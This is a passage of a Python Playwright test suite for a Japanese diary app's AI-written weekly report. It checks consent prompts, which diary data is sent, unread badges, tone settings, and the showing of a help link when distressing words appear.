        """ホームの右上の印（D-258）：読んでいない週報を読める間だけ光らせ、読んだら消す。曜日と時刻では決めない"""
        lit = lambda p: p.evaluate("document.getElementById('summary-entry').classList.contains('attention')")
        unread = lambda p: [k for k, w in json.loads(p.evaluate("localStorage.getItem('db.weekly') || '{}'")).items() if w.get("unread")]
        put = lambda **ls: "".join("localStorage.setItem('%s', %s);" % (k.replace("__", "."), json.dumps(json.dumps(v))) for k, v in ls.items())
        reports = self.WEEK_REPORTS
        page, calls = self.weekly_page(reports, day=17, hour=10, view="home")  # 火曜に開いた：作り終えたら光る
        page.wait_for_function("document.getElementById('summary-entry').classList.contains('attention')", timeout=5_000)
        self.assertEqual((len(calls), unread(page)), (1, ["2026-11-09"]))
        page.evaluate("location.hash = '#report'")  # 日報の画面を開いただけでは消えない
        self.assertEqual((lit(page), unread(page)), (True, ["2026-11-09"]))
        page.evaluate("location.hash = '#home'")
        page.click("#summary-entry")
        page.wait_for_selector("#weekly", state="visible")
        self.assertEqual((lit(page), unread(page), len(calls)), (False, [], 1))  # 読んだら消す
        page.evaluate("location.hash = '#home'")
        self.assertFalse(lit(page))
        # 週次サマリーを開いたまま作り終えた分は、読んだことにする。裏にいる間に作り終えた分は、戻って見えたとき
        page, _ = self.weekly_page(reports)
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual((lit(page), unread(page)), (False, []))
        # 印のない前からの週報は、読んだものとして扱う（更新したときに光らせない）
        page, _ = self.weekly_page(reports, view="home", extra_init=put(db__weekly={"2026-11-09": {"text": "x", "at": 1}}))
        self.assertFalse(lit(page))
        # 日曜の日報を保存したあと：開けば読めるので、作る前から光らせる。日報を保存するまでは光らせない
        page, calls = self.weekly_page(reports, day=15, hour=21, view="report", extra_init=put(db__weekly={"2026-11-02": {"text": "x", "at": 1}}))
        self.assertFalse(lit(page))
        page.fill("#report-log", "日曜は部屋を片付けた")
        page.click("#report-save")
        page.wait_for_function("document.getElementById('summary-entry').classList.contains('attention')", timeout=3_000)
        self.assertEqual(calls, [])
        page.evaluate("location.hash = '#home'")
        page.click("#summary-entry")
        page.wait_for_function("document.getElementById('weekly-line').textContent.startsWith('月曜の資料作り')", timeout=5_000)
        self.assertEqual((lit(page), unread(page), len(calls)), (False, [], 1))
        # 作れなかったとき・週報を使わないとき・同意がまだのとき・日報のない週は光らせない
        page, calls = self.weekly_page(reports, view="home", fail=True)
        page.wait_for_function("document.getElementById('weekly-status').textContent.includes('作成できませんでした')", timeout=5_000)
        self.assertEqual((len(calls), lit(page)), (1, False))
        sunday = dict(reports, **{"2026-11-15": {"mood": "good", "log": "a", "savedAt": 4, "formAt": 4}})
        for name, extra, weeks in (("オフ", put(db__prefs={"voice": False, "weekly": False}), sunday),
                                   ("同意がまだ", "localStorage.setItem('push.device', JSON.stringify({ id: 'tok', secret: '123', weekly: true }));", sunday),
                                   ("日報なし", "", {"2026-11-15": {"mood": "good", "savedAt": 4, "formAt": 4}})):
            page, calls = self.weekly_page(weeks, day=15, hour=22, view="home", extra_init=extra)
            self.assertEqual((name, lit(page), calls), (name, False, []))
        page, _ = self.weekly_page(sunday, day=15, hour=22, view="home")  # 比べるための同じ日。使う人には光る
        self.assertTrue(lit(page))

    def test_weekly_on_invite_server_needs_permission_and_consent(self):
        """招待制の送信サーバー（D-171 ⑤・D-173）：週報の権限がない端末は作らない。権限があっても、送るものに同意するまでは作らない。
        同意したら作り、前の送信サーバー向けの形（summary・previous）は送らない"""
        dev = lambda weekly: "localStorage.setItem('push.device', %s);" % json.dumps(json.dumps({"id": "Dev0123456789abcdefABC", "secret": "S" * 43, "role": "member", "weekly": weekly}))
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init=dev(False))
        page.wait_for_timeout(800)
        self.assertEqual(calls, [])
        self.assertTrue(page.is_hidden("#weekly-consent"))
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init=dev(True))
        page.wait_for_selector("#weekly-consent", state="visible", timeout=3_000)
        for text in ("外部のAIサービスへ送信します", "話し方", "送信サーバーには保存しません", "原則30日ほど残ります", "オフにすると、送信しません"):  # 送り先・残るもの・止め方を書く（D-200 ④）
            self.assertIn(text, page.text_content("#weekly-consent"))
        self.assertNotIn("Anthropic", page.text_content("#weekly-consent"))  # 固有名詞は出さない（D-175）
        self.assertEqual(calls, [])
        page.click("#weekly-consent-no")
        self.assertTrue(page.is_hidden("#weekly-consent"))
        self.assertEqual(calls, [])
        page.reload()  # 次に開いたときはまた聞く
        page.wait_for_selector("#weekly-consent", state="visible", timeout=3_000)
        page.click("#weekly-consent-yes")
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(len(calls), 1)
        self.assertNotIn("summary", calls[0])
        self.assertNotIn("previous", calls[0])
        self.assertEqual(calls[0]["v"], "weekly-v2")
        self.assertTrue(page.is_hidden("#weekly-consent"))
        self.assertTrue(json.loads(page.evaluate("localStorage.getItem('push.device')"))["consent"] == 3)

    def test_weekly_asks_again_when_more_is_sent(self):
        """送るものを増やしたら、前の内容に同意した端末にもう一度確認する（D-240）。増えたものを書く。初めての端末には出さない"""
        dev = lambda consent: "localStorage.setItem('push.device', %s);" % json.dumps(json.dumps(dict({"id": "Dev0123456789abcdefABC", "secret": "S" * 43, "role": "member", "weekly": True}, **consent)))
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init=dev({"consent": True}))
        page.wait_for_selector("#weekly-consent", state="visible", timeout=3_000)
        self.assertEqual(calls, [])
        for text in ("予定の名前", "食事と入浴の時刻", "過去3週間の調子と起床・就寝の時刻"):
            self.assertIn(text, page.text_content("#weekly-consent-more"))
        self.assertTrue(page.is_visible("#weekly-consent-more"))
        page.click("#weekly-consent-yes")
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(len(calls), 1)
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init=dev({"consent": 2}))  # D-240 のあとに同意した端末には、そのあと増えた分だけを書く（D-260）
        page.wait_for_selector("#weekly-consent", state="visible", timeout=3_000)
        self.assertEqual(calls, [])
        self.assertIn("増えたのは、日報の気分と、日報につらい言葉があったときに選んだ答えです。", page.inner_text("#weekly-consent-more"))
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init=dev({}))
        page.wait_for_selector("#weekly-consent", state="visible", timeout=3_000)
        self.assertTrue(page.is_hidden("#weekly-consent-more"))
        for where in ("#weekly-consent", "#view-set-weekly section:has(#pref-weekly) details"):
            for text in ("予定の名前", "過去3週間の調子と、起床・就寝の時刻"):
                self.assertIn(text, page.text_content(where))

    TOPIC = "localStorage.setItem('db.topic', JSON.stringify({ '2026-11-09': { text: '発表のこと\\nA<B&C', at: 1 }, '2026-11-16': { text: '今の週の話', at: 2 } }));"

    def test_weekly_sends_the_feeling(self):
        """気分（D-259）：調子の次に渡す。気分だけを書いた日も、中身のある日に数える"""
        reports = {k: dict(v) for k, v in self.WEEK_REPORTS.items()}
        reports["2026-11-09"]["feel"] = "緊張した<A&B>"
        reports["2026-11-12"] = {"mood": None, "feel": "ほっとした", "log": "", "memo": "", "savedAt": 4}
        page, calls = self.weekly_page(reports)
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        x = calls[0]["input"]
        self.assertIn('<mood>疲れた</mood>\n<feeling label="気分">緊張した＜A&B＞</feeling>\n<log label="できごと">資料作り</log>', x)
        self.assertIn('<mood>未記入</mood>\n<feeling label="気分">ほっとした</feeling>\n</day>', x)
        self.assertIn("中身のある日：4日", x)
        self.assertEqual((x.count("<feeling"), calls[0]["topic"]), (2, False))

    def test_weekly_starts_with_the_topic(self):
        """今週の話題（D-244）：その週の分を入力のいちばん上に入れ、書いてあることも伝える。「この週のこと」の1つとして出す。日ごとに書いた前の欄も渡す"""
        parts = {**self.WEEK_PARTS, "items": [{"text": "発表は通した。", "days": [], "topic": True}, *self.WEEK_PARTS["items"]][:3]}
        reports = {k: dict(v) for k, v in self.WEEK_REPORTS.items()}
        reports["2026-11-11"]["know"] = "今週は薬で眠い"
        page, calls = self.weekly_page(reports, extra_init=self.TOPIC, reply={"ok": True, "week": "2026-11-09", "v": "weekly-v2", "tone": "client", "parts": parts, "cached": False})
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        x = calls[0]["input"]
        self.assertIs(calls[0]["topic"], True)
        self.assertIn("<topic>発表のこと A＜B&C</topic>", x)
        self.assertLess(x.index("</topic>"), x.index("<facts>"))  # いちばん上
        self.assertNotIn("今の週の話", x)
        self.assertIn('label="知っておいてほしいこと（旧）">今週は薬で眠い', x)
        self.assertEqual(page.text_content("#weekly-item-list li"), "発表は通した。")  # 関係する日の記録がない話題は、曜日を付けない
        self.assertEqual(page.evaluate("Weekly.load()['2026-11-09'].topic"), "発表のこと\nA<B&C")
        self.assertTrue(page.is_hidden("#weekly-redo"))
        page, calls = self.weekly_page(self.WEEK_REPORTS)  # 書かなかった週
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual((calls[0]["topic"], "<topic>" in calls[0]["input"]), (False, False))
        page, calls = self.weekly_page({}, extra_init=self.TOPIC)  # 話題だけを書いた週は短い週報
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(calls[0]["level"], "short")

    def test_weekly_can_be_redone_after_writing_the_topic(self):
        """週報を作ったあとに今週の話題を書いた・書き直した週は、入れて書き直すボタンを1回だけ出す（D-244）"""
        saved = {"2026-11-09": {"parts": {**self.WEEK_PARTS, "headline": "前の文。"}, "tone": "client", "v": "weekly-v2", "level": "short", "at": 1, "topic": "前の話題"}}
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init=self.TOPIC + "if (!localStorage.getItem('db.weekly')) localStorage.setItem('db.weekly', %s);" % json.dumps(json.dumps(saved)))
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(calls, [])
        self.assertEqual(page.text_content("#weekly-redo"), "今週の話題を入れて書き直す")
        page.click("#weekly-redo")
        page.wait_for_function("document.getElementById('weekly-line').textContent.startsWith('月曜の資料作り')", timeout=5_000)
        self.assertEqual((calls[0]["redo"], calls[0]["topic"]), (True, True))
        self.assertTrue(page.is_hidden("#weekly-redo"))

    def test_weekly_sends_full_text(self):
        """書いた文は途中で切らずに送る（D-240。前は1つの欄を400字で切っていて、続きが抜け落ちていた）。全部の欄を上限まで書いた週でも、送信サーバーの上限に収まる"""
        end = lambda c, n: c * (n - 4) + "【末尾】"
        reports = {f"2026-11-{d:02d}": {"mood": "tired", "feel": end("え", 200), "log": end("あ", 1000), "know": end("い", 1000), "memo": end("う", 200), "tasks": ["仕" * 40 + str(i) for i in range(30)], "savedAt": d} for d in range(9, 16)}
        events = [{"id": f"e{i}", "title": "予" * 100, "allDay": True, "date": "2026-11-09", "endDate": "2026-11-15"} for i in range(30)]
        old = {"2026-11-02": {"parts": {**self.WEEK_PARTS, "headline": "前" * 70}, "tone": "client", "v": "weekly-v2", "level": "normal", "at": 1, "reply": {"text": "返" * 300, "at": 1, "edits": 0}}}
        page, calls = self.weekly_page(reports, extra_init="localStorage.setItem('db.events', %s); localStorage.setItem('db.weekly', %s);" % (json.dumps(json.dumps(events)), json.dumps(json.dumps(old))))
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        x = calls[0]["input"]
        self.assertEqual(x.count("【末尾】"), 28)
        limit = int(re.search(r"WEEKLY_V2_MAX_INPUT = (\d+)", (APP_DIR.parent / "worker" / "worker_v2.js").read_text(encoding="utf-8")).group(1))
        self.assertLess(len(x), limit)
        self.assertIn("、ほか20件</events>", x)

    def test_weekly_sends_weeks_meals_and_event_names(self):
        """数週間の流れ・食事と入浴の時刻・予定の名前（D-240）。数はアプリが数える。3日分に満たない時刻と、押していないことは書かない。予定のメモは送らない"""
        rec = lambda **k: {i: {"time": t, "at": 1} for i, t in k.items()}
        records = {"2026-11-09": rec(dinner="22:10", bath="00:20", sleep="01:30", wake="07:40"), "2026-11-10": rec(dinner="19:30", sleep="23:50", wake="07:00"),
                   "2026-11-11": rec(dinner="23:00", bath="21:00", sleep="00:10", wake="07:10"), "2026-10-26": rec(sleep="23:00"), "2026-10-27": rec(sleep="23:20"), "2026-10-28": rec(sleep="22:40")}
        reports = dict(self.WEEK_REPORTS, **{"2026-10-26": {"mood": "good", "savedAt": 1}, "2026-11-02": {"mood": "tired", "savedAt": 1}})
        events = [{"id": "e1", "title": "歯医者", "memo": "ひみつのメモ", "allDay": False, "date": "2026-11-10", "start": "10:00", "end": "11:00"},
                  {"id": "e2", "title": "旅行", "allDay": True, "date": "2026-11-14", "endDate": "2026-11-15"}]
        page, calls = self.weekly_page(reports, extra_init="localStorage.setItem('db.records', %s); localStorage.setItem('db.events', %s);" % (json.dumps(json.dumps(records)), json.dumps(json.dumps(events))))
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        x = calls[0]["input"]
        for part in ("食事と入浴のだいたいの時刻：夕食 22:10（3日分）\n", "22時以降の夕食：2日（月・水）", "0時以降の入浴：1日（月）",
                     "<weeks>\n2週前：調子を書いた1日のうち、疲れた0日・元気1日、就寝はだいたい23:00\n1週前：調子を書いた1日のうち、疲れた1日・元気0日\nこの週：調子を書いた3日のうち、疲れた2日・元気0日、就寝はだいたい0:10、起床はだいたい7:10\n</weeks>",
                     '<day w="土" date="11/14">\n<report>なし</report>\n<events>旅行</events>\n</day>', "<events>歯医者</events>"):
            self.assertIn(part, x)
        self.assertNotIn("ひみつのメモ", x)
        self.assertEqual(calls[0]["days"], ["月", "火", "水", "金", "土", "日"])  # 予定だけの日も、根拠の曜日にしてよい
        page, calls = self.weekly_page(self.WEEK_REPORTS)  # 前の週の記録がなければ、流れは出さない
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        for word in ("<weeks>", "だいたいの時刻", "<events>", "以降の"):
            self.assertNotIn(word, calls[0]["input"])

    TIMER_DAYS = "localStorage.setItem('db.stats', %s);" % json.dumps(json.dumps(
        {"days": {"2026-11-09": {"timers": {"pomo": 2, "bath": 1}}, "2026-11-10": {"timers": {"pomo": 1, "other": 1}}, "2026-11-16": {"timers": {"work": 5}}}, "closedThrough": "2026-11-15"}))

    def test_weekly_always_includes_timer_use(self):
        """D-233（D-212 を改める）：タイマーの使用回数は、選ぶ所がなく、いつも週報に渡す。使った分だけを、回数と曜日で書く。前に「含めない」を選んだ端末も同じ"""
        for prefs in ("", "localStorage.setItem('db.prefs', JSON.stringify({ voice: false, weeklyTimer: 'off' }));"):
            page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init=self.TIMER_DAYS + prefs)
            page.wait_for_selector("#weekly", state="visible", timeout=5_000)
            x = calls[0]["input"]
            self.assertIn("最後まで進んだタイマー（使った分だけ）：ポモドーロの作業3回、入浴のタイマー1回、その他のタイマー1回", x)  # 今週の分（11/16）は入れない
            self.assertIn("<life>ポモドーロの作業2回、入浴のタイマー1回</life>", x)
            self.assertIn('<day w="火" date="11/10">\n<report>なし</report>\n<life>ポモドーロの作業1回、その他のタイマー1回</life>\n</day>', x)
            self.assertEqual(calls[0]["days"], ["月", "火", "水", "金"])  # タイマーだけの日も、根拠の曜日にしてよい
            self.assertEqual(page.locator("#weekly-timer-ask, #pref-weekly-timer").count(), 0)  # 聞く面も、設定の行もない
        self.assertIn("タイマーの使用回数", page.text_content("#view-set-weekly section:has(#pref-weekly) details"))  # 送るものの説明には書く

        page, calls = self.weekly_page(self.WEEK_REPORTS)  # 使わなかった週は、何も書かない
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertNotIn("タイマー", calls[0]["input"])

    def test_weekly_consent_names_timer_use(self):
        """D-212・D-233：招待で登録した端末は、同意するまで何も送らない。同意の文に、タイマーの使用回数も書いてある"""
        dev = "localStorage.setItem('push.device', %s);" % json.dumps(json.dumps({"id": "Dev0123456789abcdefABC", "secret": "S" * 43, "role": "member", "weekly": True}))
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init=dev + self.TIMER_DAYS)
        page.wait_for_selector("#weekly-consent", state="visible", timeout=3_000)
        self.assertIn("タイマーの使用回数", page.text_content("#weekly-consent"))
        self.assertEqual(calls, [])
        page.click("#weekly-consent-yes")
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertIn("ポモドーロの作業3回", calls[0]["input"])

    def test_weekly_counts_timer_finished_while_closed(self):
        """D-212：日曜の夜に閉じている間に終わったタイマーも、月曜に開いて作る週報に入る"""
        ms = lambda h, m: int(datetime(2026, 11, 15, h, m).timestamp() * 1000)
        timer = {"running": {"name": "ひみつの名前", "minutes": 20, "kind": "bath", "startedAt": ms(22, 0), "endAt": ms(22, 20), "taskId": None, "line": None, "text": "時間だ。", "notify": "ok"}}
        init = "if (!localStorage.getItem('db.timer')) localStorage.setItem('db.timer', %s);" % json.dumps(json.dumps(timer))
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init=init + "localStorage.setItem('db.prefs', JSON.stringify({ voice: false }));")
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertIn('<day w="日" date="11/15">\n<report>なし</report>\n<life>入浴のタイマー1回</life>', calls[0]["input"])
        self.assertNotIn("ひみつの名前", calls[0]["input"])

    def test_timer_use_is_counted_only_when_finished(self):
        """D-212：最後まで進んだ回数だけを、種類ごとに日ごとで残す。途中でやめた分・自分で付けた名前・分数は残さない"""
        used = lambda page: {k: v["timers"] for k, v in json.loads(page.evaluate("localStorage.getItem('db.stats')") or "{}").get("days", {}).items() if "timers" in v}
        state = {"list": [{"id": "bath", "name": "入浴", "minutes": 20}, {"id": "x1", "name": "ひみつの名前", "minutes": 7}]}
        page = self.routed_timer_page([], state=state)
        page.click(".timer-row[data-id=bath] .timer-start")
        page.clock.run_for(60_000)
        page.click("#timer-pause")
        page.clock.run_for(2_000)
        page.wait_for_timeout(600)  # 止めた直後の0.5秒は「終了」を受けない（D-208）
        page.click("#timer-stop")
        self.assertEqual(used(page), {})  # 途中でやめた
        for row, minutes in (("bath", 20), ("x1", 7)):
            page.click(f".timer-row[data-id={row}] .timer-start")
            page.clock.run_for(minutes * 60_000 + 1_000)
            page.wait_for_selector("#timer-done", state="visible", timeout=3_000)
            page.click("#timer-close")
        self.assertEqual(used(page), {"2026-11-09": {"bath": 1, "other": 1}})
        self.assertNotIn("ひみつの名前", page.evaluate("localStorage.getItem('db.stats')"))
        # ポモドーロ：作業だけを数える（休憩は数えない）。閉じている間に進んだ分も、日ごとに数える（朝4時区切り）
        ms = lambda d, h, m: int(datetime(2026, 11, d, h, m).timestamp() * 1000)
        pomo = {"conf": {"work": 25, "short": 5, "long": 15, "rounds": 4, "autoBreak": True, "autoWork": True}, "run": {"phase": "work", "state": "running", "minutes": 25, "endAt": ms(9, 9, 0), "done": 0, "ended": None, "endedAt": None, "ahead": 0}}
        page.evaluate("s => { localStorage.setItem('db.pomodoro', s); Timer.render(); }", json.dumps(pomo))
        first = used(page)["2026-11-09"]["pomo"]
        self.assertGreaterEqual(first, 3)  # 9:00・9:30・10:00・（10:30 前後）
        page.evaluate("Timer.render()")
        self.assertEqual(used(page)["2026-11-09"], {"bath": 1, "other": 1, "pomo": first})  # 描き直しても増えない

    def test_weekly_comment_sends_chosen_tone(self):
        """週報を頼むとき、設定した話し方（D-082）を送信サーバーに伝える"""
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init="localStorage.setItem('db.prefs', JSON.stringify({ voice: false, tone: 'sweet' }));")
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(calls[0]["tone"], "sweet")
        self.assertIn("<mode>身内</mode>", calls[0]["input"])  # 送信サーバーの <mode name> と同じ名前（D-250）
        self.assertIn('<mode name="身内">', (APP_DIR.parent / "worker" / "worker_v2.js").read_text(encoding="utf-8"))

    def test_weekly_redo_once_after_tone_change(self):
        """W-6（D-148）：話し方を変えた週は「今の話し方で書き直す」を1回だけ出す。押すと確かめずに作り直し、返事は残す"""
        saved = {"2026-11-09": {"parts": {"headline": "前の話し方の文。", "items": [], "next": None, "aside": None, "safety": False}, "tone": "client", "v": "weekly-v2", "level": "short", "at": 1,
                                "reply": {"text": "短めで", "at": 1, "edits": 0}}}
        page, calls = self.weekly_page(self.WEEK_REPORTS, extra_init="localStorage.setItem('db.weekly', %s); localStorage.setItem('db.prefs', JSON.stringify({ voice: false, tone: 'friend' }));" % json.dumps(json.dumps(saved)))
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(calls, [])
        self.assertTrue(page.is_visible("#weekly-redo"))
        self.assertEqual(page.text_content("#weekly-redo"), "今の話し方で書き直す")
        page.click("#weekly-redo")
        page.wait_for_function("document.getElementById('weekly-line').textContent.startsWith('月曜の資料作り')", timeout=5_000)
        self.assertEqual((calls[0]["redo"], calls[0]["tone"]), (True, "friend"))
        stored = json.loads(page.evaluate("localStorage.getItem('db.weekly')"))["2026-11-09"]
        self.assertEqual((stored["tone"], stored["redone"], stored["reply"]["text"]), ("friend", True, "短めで"))
        self.assertTrue(page.is_hidden("#weekly-redo"))
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click(".tone-modes button[data-tone=sweet]")  # もう一度変えても、書き直しは1週1回まで
        page.evaluate("location.hash = '#summary'")
        self.assertTrue(page.is_hidden("#weekly-redo"))
        self.assertEqual(len(calls), 1)

    def test_weekly_old_worker_text_and_app_checks(self):
        """貼り替える前の送信サーバー（text だけ返す）：1段落で出し、書き直しは出さない。
        新しい形でも、アプリでも確かめる：記録のない曜日を根拠にした項目は落とす。安全（safety）のときは来週へ・添えを出さない"""
        page, calls = self.weekly_page(self.WEEK_REPORTS, reply={"ok": True, "week": "2026-11-09", "text": "疲れた日が多い週だったな。", "cached": False},
                                       extra_init="localStorage.setItem('db.prefs', JSON.stringify({ voice: false, tone: 'friend' }));")
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(page.text_content("#weekly-line"), "疲れた日が多い週だったな。")
        self.assertTrue(page.is_hidden("#weekly-items"))
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.weekly')"))["2026-11-09"].get("tone"), None)
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click(".tone-modes button[data-tone=sweet]")
        page.evaluate("location.hash = '#summary'")
        self.assertTrue(page.is_hidden("#weekly-redo"))
        parts = {"headline": "受け止める。", "items": [{"text": "火曜のこと。", "days": ["火"]}, {"text": "月曜のこと。", "days": ["月"]}],
                 "next": {"text": "来週の一手。", "days": ["金"]}, "aside": "添え。", "safety": True}
        page, calls = self.weekly_page(self.WEEK_REPORTS, reply={"ok": True, "week": "2026-11-09", "v": "weekly-v2", "tone": "client", "parts": parts, "cached": False})
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(page.eval_on_selector_all("#weekly-item-list li", "els => els.map((e) => e.textContent)"), ["月曜のこと。（月）"])
        self.assertTrue(page.is_hidden("#weekly-next"))
        self.assertTrue(page.is_hidden("#weekly-aside"))
        # 頼んだ長さ（1項目65字まで）を少し超えても消えない。90字を超えたものだけ落とす（D-242）
        parts = {"headline": "あ" * 90, "items": [{"text": "い" * n, "days": ["月"]} for n in (66, 90, 91)],
                 "next": {"text": "う" * 90, "days": ["月"]}, "aside": "え" * 50, "safety": False}
        page, calls = self.weekly_page(self.WEEK_REPORTS, reply={"ok": True, "week": "2026-11-09", "v": "weekly-v2", "tone": "client", "parts": parts, "cached": False})
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(page.text_content("#weekly-line"), "あ" * 90)
        self.assertEqual(page.eval_on_selector_all("#weekly-item-list li", "els => els.map((e) => e.textContent)"), ["い" * 66 + "（月）", "い" * 90 + "（月）"])
        self.assertEqual(page.text_content("#weekly-next-text"), "う" * 90 + "（月）")
        self.assertEqual(page.text_content("#weekly-aside"), "え" * 50)

    HEAVY_WEEK = {"2026-11-09": {"mood": "tired", "log": "会議", "savedAt": 1}, "2026-11-11": {"mood": "normal", "log": "資料", "savedAt": 2}}

    def test_weekly_help_only_after_advice(self):
        """つらい言葉（D-260）：週報の画面では、日報の言葉だけでは案内を出さない。相談を勧めた週報の下にだけ、小さく「相談できる所」を出す"""
        reports = dict(self.HEAVY_WEEK, **{"2026-11-12": {"mood": "tired", "feel": "もう消えたい", "savedAt": 4}})
        help_shown = lambda p: p.is_visible("#weekly-help")
        page, calls = self.weekly_page(reports, fail=True)  # 週報が作れなかった週
        page.wait_for_function("document.getElementById('weekly-status').textContent.includes('作成できませんでした')", timeout=5_000)
        self.assertEqual(page.locator("#view-summary a[href*=mhlw]:visible").count(), 0)
        base = {"headline": "受け止める。", "items": [{"text": "月曜のこと。", "days": ["月"]}], "next": None, "aside": None}
        for flags, want in (({"safety": True, "consult": False, "medical": False}, False), ({"safety": True, "consult": True, "medical": False}, True),
                            ({"safety": False, "consult": True, "medical": False}, True), ({"safety": False, "consult": False, "medical": True}, False),
                            ({"safety": True}, True), ({"safety": False}, False)):  # 後ろの2つは、貼り替える前の送信サーバー（safety なら、いつも勧めていた）
            page, calls = self.weekly_page(reports, reply={"ok": True, "week": "2026-11-09", "v": "weekly-v2", "tone": "client", "parts": dict(base, **flags), "cached": False})
            page.wait_for_selector("#weekly", state="visible", timeout=5_000)
            self.assertEqual(help_shown(page), want, flags)
        page, calls = self.weekly_page(reports, reply={"ok": True, "week": "2026-11-09", "v": "weekly-v2", "tone": "client", "parts": dict(base, safety=True, consult=True, medical=False), "cached": False})
        page.wait_for_selector("#weekly-help", state="visible", timeout=5_000)
        self.assertEqual(page.get_attribute("#weekly-help", "href"), "https://www.mhlw.go.jp/mamorouyokokoro/")
        self.assertEqual([page.text_content("#weekly-help .help-name"), page.text_content("#weekly-help .help-from")], ["相談できる所", "厚生労働省「まもろうよ こころ」"])
        self.assertTrue(page.evaluate("document.getElementById('weekly').getBoundingClientRect().bottom <= document.getElementById('weekly-help').getBoundingClientRect().top"))  # 週報の下
        self.assertTrue(page.eval_on_selector("#weekly-help", "e => !e.closest('.dialogue') && e.getBoundingClientRect().height >= 44"))

    def test_weekly_sends_answer_to_heavy_words(self):
        """つらい言葉（D-260）：本人の答えを渡す。「言葉のあや」の日は数えない。相談を勧めるのは、作る日かその前の日に書いてあるか、2日以上あるとき"""
        heavy = lambda w, a: {"words": [w], "answer": a, "at": 1}
        tag = lambda c, t: re.search(r"<%s>(.*?)</%s>" % (t, t), c["input"]).group(1)
        thu = lambda **x: dict({"mood": "tired", "feel": "消えたい", "savedAt": 4}, **x)
        def sent(extra, **kw):
            page, calls = self.weekly_page(dict(self.HEAVY_WEEK, **extra), **kw)
            page.wait_for_selector("#weekly", state="visible", timeout=5_000)
            return calls[0]
        c = sent({"2026-11-12": thu(heavy=heavy("消えたい", "yes"))})  # 木曜だけ。月曜に作る
        self.assertIn('<words answer="そういう気持ちがある">消えたい</words>', c["input"])
        self.assertEqual((c["safety"], c["consult"], tag(c, "recent_days"), tag(c, "consulted_last_week"), tag(c, "medical_allowed")), (True, False, "日", "no", "yes"))
        c = sent({"2026-11-12": thu()})  # 聞く前の版で保存した日は「答えていない」
        self.assertIn('<words answer="答えていない">消えたい</words>', c["input"])
        self.assertEqual((c["safety"], c["consult"]), (True, False))
        c = sent({"2026-11-12": thu(heavy=heavy("消えたい", "no"))})
        self.assertIn('<words answer="言葉のあや">消えたい</words>', c["input"])
        self.assertEqual((c["safety"], c["consult"]), (False, False))
        c = sent({"2026-11-12": thu(heavy=heavy("消えたい", "no"), log="死にたい")})  # 「言葉のあや」のあとに、別の言葉を書き足した
        self.assertEqual((c["safety"], c["consult"]), (True, False))
        c = sent({"2026-11-12": thu(), "2026-11-13": {"mood": "tired", "log": "死にたい", "savedAt": 5}})  # 2日
        self.assertEqual((c["safety"], c["consult"]), (True, True))
        c = sent({"2026-11-15": thu()})  # 作る日の前の日（日曜）
        self.assertEqual((c["safety"], c["consult"]), (True, True))
        c = sent({"2026-11-15": thu()}, day=17)  # 火曜に作ると、日曜は前の日ではない
        self.assertEqual((c["safety"], c["consult"], tag(c, "recent_days")), (True, False, "なし"))
        c = sent({"2026-11-04": thu()})  # 前の週に書いてあっただけ
        self.assertEqual((c["safety"], c["consult"]), (False, False))
        # 前の週に相談を勧めたか・3週前までに受診を勧めたか（この週と合わせて4週間に1回）
        week = lambda key, **parts: "localStorage.setItem('db.weekly', %s);" % json.dumps(json.dumps({key: {"parts": dict({"headline": "前の週。", "items": [], "next": None, "aside": None, "safety": False}, **parts), "tone": "client", "v": "weekly-v2", "at": 1}}))
        for key, parts, want in (("2026-11-02", {"consult": True, "medical": False}, ("yes", "yes")), ("2026-11-02", {"safety": True}, ("yes", "yes")),
                                 ("2026-11-02", {"consult": False, "medical": True}, ("no", "no")), ("2026-10-19", {"consult": False, "medical": True}, ("no", "no")),
                                 ("2026-10-12", {"consult": False, "medical": True}, ("no", "yes")), ("2026-11-02", {"headline": "頭痛が続いた。医療機関に相談してくれ。"}, ("no", "no"))):
            c = sent({}, extra_init=week(key, **parts))
            self.assertEqual((tag(c, "consulted_last_week"), tag(c, "medical_allowed")), want, (key, parts))

    def test_weekly_levels_and_errors(self):
        """W-2（D-148。spec §5）：書いた日が0日 → AI を呼ばず決まった一言。3日以上かつ80字以上 → 通常版。
        作れなかったら理由と決まった一言を出し、開いている間は続けて呼ばない。週報をオフにしたら呼ばない"""
        moods_only = {"2026-11-09": {"mood": "tired", "savedAt": 1}, "2026-11-10": {"mood": "good", "savedAt": 2}}
        page, calls = self.weekly_page(moods_only, extra_init="localStorage.setItem('db.prefs', JSON.stringify({ voice: false, tone: 'sweet' }));")
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        page.wait_for_timeout(300)
        self.assertEqual(calls, [])
